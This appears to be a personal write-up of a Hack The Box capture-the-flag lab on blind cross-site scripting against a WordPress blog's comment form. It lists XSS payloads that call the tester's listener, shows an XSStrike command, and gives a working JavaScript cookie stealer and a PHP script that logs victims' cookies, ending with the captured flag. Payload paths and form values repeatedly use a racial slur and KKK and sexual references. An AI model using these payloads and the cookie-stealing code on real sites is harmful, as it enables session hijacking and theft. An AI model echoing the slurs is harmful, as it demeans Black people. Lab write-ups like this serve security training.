---
"Type:": HTB_Section
tags:
  - assessment
  - XSS
  - web
  - htb
  - section
Links:
  - "[[Introduction to cross site scripting (XSS)]]"
  - "[[Session Hijacking]]"
  - "[[Preventing XSS vulnerabilities]]"
---
___
Here is the scenario:

> [!Scenario] Scenario
> We are performing a Web Application Penetration Testing task for a company that hired you, which just released their new `Security Blog`. In our Web Application Penetration Testing plan, we reached the part where you must test the web application against Cross-Site Scripting vulnerabilities (XSS).

# Mission:
Capture the flag inside `document.cookies`, using a XSS vulnerability found in the web application.
1. Identify a user-input field that is vulnerable to an XSS vulnerability
2. Find a working XSS payload that executes JavaScript code on the target's browser
3. Using the `Session Hijacking` techniques, try to steal the victim's cookies, which should contain the flag
```
10.129.119.121
```

Found a search function at:
```
http://10.129.234.166/assessment/?s=test
```
Found a commenting function at:
```
POST http://10.129.234.166/assessment/wp-comments-post.php
```
Here are all of the parameters we will test:
```
comment=nigger&author=test&email=test%40test.test&url=http%3A%2F%2Ffeetjobs.com&submit=Post+Comment&comment_post_ID=8&comment_parent=0
```
Since we are attempting a blind XSS, on the admins panel, lets try to test all the parameters, by sending a request to our http server.

Simple idea:
```
<script src="http://10.10.14.201:69696/nigger1"></script>
"><script src="http://10.10.14.201:69696/nigger1"></script>
'><script src='http://10.10.14.201:69696/nigger1'></script>
"><script src="http://10.10.14.201:69696/nigger1"></script><!--
<img src="http://10.10.14.201:69696/nigger1">
"><img src="http://10.10.14.201:69696/nigger1">
'><img src='http://10.10.14.201:69696/nigger1'>
'><img src="http://10.10.14.201:69696/nigger1"><!--
<><img src="http://10.10.14.201:69696/nigger1">
#"><img src="http://10.10.14.201:6969/nigger1">
<ScrIPt src="http://10.10.14.201:6969/nigger1"></ScRipT>
<img src='http://10.10.14.201:6969/nigger1' <
<img/src='http://10.10.14.201:6969/nigger1'>
xss@example.com(<img src='http://10.10.14.201:6969/nigger1'>)
"><svg/xmlns='http://10.10.14.201:6969/nigger1'>"@x.y
<script>document.location='http://10.10.14.201:6969/nigger1'</script>
<video src='http://10.10.14.201:6969/nigger1'>
<script>$.getScript("http://10.10.14.201:6969/nigger1")</script>
';"/><script/src=http://10.10.14.201:6969/nigger1/
';"/></div><script/src=http://10.10.14.201:6969/nigger1/
```
We will be using the tool `XSStrike` to test each parameter:
```bash
xsstrike -u "http://10.129.165.241/assessment/wp-comments-post.php" --data "comment=INJECT_HERE&author=horny&email=hornynigger%40kkk.cum&url=feetjobs.com&submit=Post+Comment&comment_post_ID=8&comment_parent=0" --file "fuzzybaby.txt" --proxy
```
After long testing the payloads that ended up working are: `';"/><script/src=http://10.10.14.201:6969/nigger1/` here is the connection string:
```
listening on [any] 6969 ...
connect to [10.10.14.201] from (UNKNOWN) [10.129.119.121] 47624
GET /nigger1/%3C/div HTTP/1.1
Host: 10.10.14.201:6969
Connection: keep-alive
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/91.0.4472.101 Safari/537.36
Accept: */*
Referer: http://127.0.0.1/
Accept-Encoding: gzip, deflate
Accept-Language: en-US
```
Now lets set up a script file, that will redirect them to a cookie robber.
Here is the content of the cookie stealer: `script.js`
```javascript
new Image().src='http://10.10.14.201:6969/index.php?c='+document.cookie
```
Now lets make the PHP file that actually steals the cookies heheheh: `index.php`
```php 
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```
Now to serve this:
```bash
sudo php -S 0.0.0.0:6969
```
Final payload:
```
';"/><script/src=http://10.10.14.201:6969/script.js
```
The server seems to append also the script tags next to the payload malforming the requests:
```
[200]: GET /nigger1/%3C/div
```
We need to insert something that will comment out the second part to not malform our request and load the script properly like `? or &` or wrapping the url with `' "`.
And wrapping the url with `'` was enough, here is the results:
```
GET /index.php?c=wordpress_test_cookie=WP%20Cookie%20check;%20wp-settings-time-2=1787834352;%20flag=HTB{cr055_5173_5cr1p71n6_n1nj4}
```
`HTB{cr055_5173_5cr1p71n6_n1nj4}`
Yessirrr!!!!
